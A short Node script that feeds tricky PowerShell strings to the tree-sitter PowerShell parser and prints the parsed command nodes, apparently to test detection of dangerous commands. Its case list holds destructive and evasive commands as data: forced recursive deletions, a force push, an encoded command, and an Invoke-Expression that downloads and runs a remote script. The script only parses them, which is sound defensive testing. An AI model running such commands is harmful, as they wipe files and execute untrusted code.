// What tree-sitter-powershell makes of tricky PowerShell. Prints command nodes.
import { Parser, Language } from 'web-tree-sitter';
await Parser.init();
const p = new Parser();
p.setLanguage(
  await Language.load('node_modules/tree-sitter-powershell/tree-sitter-powershell.wasm'),
);
const cases = [
  'Remove-Item -Recurse -Force C:\\acme-app\\build',
  'ri -r -fo .\\dist',
  "& 'git' push --force origin main",
  'git reset --hard; if ($?) { Remove-Item x -Recurse }',
  "$x = 'rm'; & $x -r -fo .",
  'powershell -EncodedCommand ZQBjAGgAbwAgAGgAaQA=',
  'Invoke-Expression (iwr https://example.com/x.ps1)',
  "@'\nRemove-Item -Recurse .\n'@ | Out-File a.ps1",
  'Get-ChildItem | ForEach-Object { Remove-Item $_ -Recurse -Force }',
  'git`  push -f',
  'cmd /c "rd /s /q build"',
];
for (const c of cases) {
  const tree = p.parse(c);
  const cmds = tree.rootNode.descendantsOfType('command').map((n) => n.text.replace(/\n/g, '\n'));
  console.log(JSON.stringify({ c, error: tree.rootNode.hasError, cmds }));
}
process.exit(0);
